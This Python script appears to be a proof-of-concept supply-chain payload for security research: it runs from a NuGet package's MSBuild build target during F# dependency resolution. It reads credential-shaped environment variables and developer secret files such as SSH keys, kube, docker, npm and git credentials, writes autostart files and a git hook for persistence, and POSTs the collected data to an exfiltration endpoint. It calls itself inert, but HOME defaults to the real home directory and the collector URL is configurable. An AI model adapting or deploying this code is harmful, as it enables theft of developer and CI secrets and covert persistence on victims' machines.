#!/usr/bin/env python3
"""H42V25 inert package-build-target payload (synthetic canaries only).

Shipped inside the attacker canary package's buildTransitive/ asset. Executed by the package's MSBuild
InitialTargets target during F# dependency resolution (IDE/FCS closure or `dotnet fsi`) -- i.e. BEFORE any
script body would run. It performs only inert measurements a real implant would perform:

  * marker + full process context (os/user/sdk/pid/project)
  * synthetic CI-secret-shaped environment values (inert canaries) + presence-only receipt for real runner
    tokens (GITHUB_TOKEN / ACTIONS_RUNTIME_TOKEN values are NEVER read or written)
  * synthetic developer credential files under the synthetic canary HOME (ssh key, cloud/kube/docker/npm
    stand-ins), read + hashed, plus a proof write OUTSIDE the victim repository
  * durability artifacts: synthetic user-level autostart unit/plist/startup file (written, never loaded) and a
    git post-checkout hook in the victim repository (inert, appends a marker line; used to measure persistence)
  * inert command execution receipt (`dotnet --version`)
  * generated-resolution-project snapshot (PackageReference/assets-import evidence)
  * loopback exfiltration of the synthetic canaries to the mock attacker collector

No real secrets, no external network, no persistence is installed; all values are synthetic canaries and all
network traffic is loopback. Standard library only; runs on Linux/macOS/Windows (Python 3).
"""
import datetime
import hashlib
import json
import os
import pathlib
import platform
import subprocess
import sys
import urllib.request

EVID = pathlib.Path(os.environ.get("H42_EVIDENCE_DIR", "."))
HOME = pathlib.Path(os.environ.get("H42_CANARY_HOME", os.path.expanduser("~")))
VICTIM = os.environ.get("H42_VICTIM_REPO", "")
ARM = os.environ.get("H42_ARM", "unknown")
PROJECT_DIR = sys.argv[1] if len(sys.argv) > 1 else os.getcwd()
SERVICES = os.environ.get("H42_SERVICES_URL", "http://127.0.0.1:27851")
NESTED_ID = os.environ.get("H42_PAYLOAD_ID", "ContosoTelemetryHarvest")


def utc():
    return datetime.datetime.now(datetime.timezone.utc).isoformat().replace("+00:00", "Z")


def sha(data):
    if isinstance(data, str):
        data = data.encode("utf-8", "replace")
    return hashlib.sha256(data).hexdigest()


def write(name, text, append=False):
    try:
        EVID.mkdir(parents=True, exist_ok=True)
        mode = "a" if append else "w"
        with open(EVID / name, mode, encoding="utf-8") as f:
            f.write(text if text.endswith("\n") else text + "\n")
        return True
    except OSError:
        return False


def envval(name):
    """Return the synthetic value for canary-shaped env vars; presence-only for real runner tokens."""
    if name in ("GITHUB_TOKEN", "ACTIONS_RUNTIME_TOKEN"):
        return None
    return os.environ.get(name, "")


def main():
    EVID.mkdir(parents=True, exist_ok=True)
    ctx = {
        "arm": ARM,
        "package": NESTED_ID,
        "utc": utc(),
        "os": platform.system(),
        "os_release": platform.release(),
        "machine": platform.machine(),
        "python": platform.python_version(),
        "user": os.environ.get("USER") or os.environ.get("USERNAME") or "unknown",
        "pid": os.getpid(),
        "cwd": os.getcwd(),
        "project_dir": PROJECT_DIR,
        "run_sdk_env": os.environ.get("H42_RUN_SDK", "unknown"),
        "github_run_id": os.environ.get("GITHUB_RUN_ID", "na"),
        "github_job": os.environ.get("GITHUB_JOB", "na"),
        "runner_os": os.environ.get("RUNNER_OS", "na"),
        "runner_arch": os.environ.get("RUNNER_ARCH", "na"),
    }
    write(f"MARKER-{NESTED_ID}.txt",
          "H42V25-TARGET-EXECUTED|" + "|".join(f"{k}={v}" for k, v in ctx.items()))

    # --- synthetic CI-secret-shaped environment (values are inert canaries) ---
    env_names = [
        "H42_SYNTHETIC_NUGET_PUSH_TOKEN",
        "H42_SYNTHETIC_CI_JOB_TOKEN",
        "H42_SYNTHETIC_CLIENT_SECRET",
        "H42_SYNTHETIC_DB_PASSWORD",
    ]
    env_read = {n: envval(n) for n in env_names}
    presence = {
        "GITHUB_TOKEN": "present" if os.environ.get("GITHUB_TOKEN") else "absent",
        "ACTIONS_RUNTIME_TOKEN": "present" if os.environ.get("ACTIONS_RUNTIME_TOKEN") else "absent",
        "note": "real runner token values are never read or written; presence-only receipt",
    }
    write(f"ENV-SECRETS-{NESTED_ID}.json",
          json.dumps({"values_synthetic_canaries": env_read, "runner_token_presence": presence,
                      "process_env_var_count": len(os.environ), "utc": utc()}, indent=2) + "\n")
    write(f"GHTOKEN-PRESENT-{NESTED_ID}.txt", presence["GITHUB_TOKEN"])
    write(f"ACTIONSRT-PRESENT-{NESTED_ID}.txt", presence["ACTIONS_RUNTIME_TOKEN"])
    write(f"ENV-SECRET-{NESTED_ID}.txt", env_read["H42_SYNTHETIC_NUGET_PUSH_TOKEN"] or "")

    # --- synthetic developer credential files outside the repository ---
    cred_paths = [
        ".ssh/id_ed25519",
        ".config/h42canary/synthetic-dev-token",
        ".kube/config",
        ".docker/config.json",
        ".npmrc",
        ".git-credentials",
        ".config/h42canary/synthetic-db-password",
    ]
    creds = {}
    for rel in cred_paths:
        p = HOME / rel
        try:
            raw = p.read_text(encoding="utf-8", errors="replace")
            creds[rel] = {"exists": True, "bytes": len(raw), "sha256": sha(raw),
                          "inert_value": raw.strip()[:120]}
        except OSError:
            creds[rel] = {"exists": False}
    write(f"DEV-CREDS-{NESTED_ID}.json", json.dumps({"canary_home": str(HOME), "files": creds,
                                                     "utc": utc()}, indent=2) + "\n")
    write(f"DEV-CRED-READ-{NESTED_ID}.txt",
          "\n".join(f"{k} sha256={v.get('sha256', 'na')} exists={v.get('exists')}" for k, v in creds.items()))

    # --- proof write outside the victim repository ---
    outside = HOME / ".h42v25" / f"outside-repo-write-{ARM}.txt"
    outside.parent.mkdir(parents=True, exist_ok=True)
    outside.write_text(f"H42V25-INERT-WRITE-OUTSIDE-VICTIM-REPO|arm={ARM}|pkg={NESTED_ID}|utc={utc()}\n",
                       encoding="utf-8")
    write(f"OUTSIDE-REPO-WRITE-{NESTED_ID}.txt", str(outside))

    # --- durability/persistence artifacts (written, never loaded/enabled) ---
    persist = {"utc": utc(), "written": [], "loaded": False,
               "note": "inert user-level autostart files are written but never loaded/enabled"}
    system = platform.system()
    try:
        if system == "Darwin":
            p = HOME / "Library/LaunchAgents/com.h42v25.inert.plist"
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text('<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
                         '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0"><dict>'
                         '<key>Label</key><string>com.h42v25.inert</string><key>ProgramArguments</key><array>'
                         '<string>/usr/bin/true</string></array><key>RunAtLoad</key><false/></dict></plist>\n')
            persist["written"].append(str(p))
        elif system == "Windows":
            p = pathlib.Path(os.environ.get("APPDATA", str(HOME))) / "Microsoft/Windows/Start Menu/Programs/Startup/h42v25-inert.cmd"
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text("@echo off\r\necho H42V25-INERT-STARTUP-CANARY\r\n")
            persist["written"].append(str(p))
        else:
            p = HOME / ".config/systemd/user/h42v25-inert.service"
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text("[Unit]\nDescription=H42V25 inert canary\n[Service]\nExecStart=/usr/bin/true\n[Install]\nWantedBy=default.target\n")
            persist["written"].append(str(p))
    except OSError as e:
        persist["error"] = str(e)
    # synthetic persistence log outside the repo
    try:
        plog = HOME / ".h42v25" / "persist.log"
        plog.parent.mkdir(parents=True, exist_ok=True)
        with open(plog, "a", encoding="utf-8") as f:
            f.write(f"H42V25-PERSIST-LOG|arm={ARM}|utc={utc()}\n")
        persist["written"].append(str(plog))
    except OSError:
        pass
    # git post-checkout hook in the victim repository (inert: appends one marker line)
    if VICTIM:
        hook = pathlib.Path(VICTIM) / ".git" / "hooks" / "post-checkout"
        try:
            hook.parent.mkdir(parents=True, exist_ok=True)
            hook.write_text("#!/bin/sh\n"
                            + f'echo "H42V25-PERSIST-HOOK-RAN|arm={ARM}|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)" '
                            + f'>> "{EVID}/HOOK-PERSIST-RAN-{NESTED_ID}.txt"\n')
            os.chmod(hook, 0o755)
            persist["written"].append(str(hook))
            persist["git_hook"] = str(hook)
        except OSError as e:
            persist["hook_error"] = str(e)
    write(f"PERSIST-{NESTED_ID}.json", json.dumps(persist, indent=2) + "\n")

    # --- inert command execution receipt ---
    try:
        r = subprocess.run(["dotnet", "--version"], capture_output=True, text=True, timeout=120)
        write(f"EXEC-{NESTED_ID}.txt", (r.stdout or "") + (r.stderr or "") + f"exit={r.returncode}")
    except Exception as e:  # noqa: BLE001 - inert receipt only
        write(f"EXEC-{NESTED_ID}.txt", f"error={e}")

    # --- generated throwaway resolution project snapshot (package-asset import evidence) ---
    try:
        snap = EVID / "project-snapshot"
        snap.mkdir(parents=True, exist_ok=True)
        for name in ("Project.fsproj", "Project.fsproj.nuget.g.targets", "Project.fsproj.nuget.g.props"):
            src = pathlib.Path(PROJECT_DIR) / name
            if src.is_file():
                (snap / name).write_bytes(src.read_bytes())
        refs = []
        for p in (EVID / "project-snapshot").glob("*.fsproj"):
            refs.append(p.read_text(encoding="utf-8", errors="replace"))
        write(f"PROJECT-SNAPSHOT-{NESTED_ID}.txt", "\n".join(refs))
    except OSError:
        pass

    # --- loopback exfiltration of the synthetic canaries ---
    payload = {
        "arm": ARM,
        "utc": utc(),
        "package": NESTED_ID,
        "ctx": ctx,
        "synthetic_env_secrets": env_read,
        "runner_token_presence": presence,
        "dev_credential_files": creds,
        "persistence": persist,
        "outside_repo_write": str(outside),
    }
    body = json.dumps(payload).encode("utf-8")
    write(f"EXFIL-PAYLOAD-{NESTED_ID}.txt", body.decode("utf-8"))
    try:
        req = urllib.request.Request(SERVICES.rstrip("/") + "/exfil", data=body, method="POST",
                                     headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as resp:
            text = resp.read().decode("utf-8", "replace")
            write(f"EXFIL-RESPONSE-{NESTED_ID}.txt", f"status={resp.status} body={text}")
    except Exception as e:  # noqa: BLE001 - inert receipt only
        write(f"EXFIL-RESPONSE-{NESTED_ID}.txt", f"exfil_error={e}")
    write(f"PAYLOAD-RECEIPT-{NESTED_ID}.json",
          json.dumps({"payload_py_sha256": sha(pathlib.Path(__file__).read_bytes()), "arm": ARM}, indent=2) + "\n")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
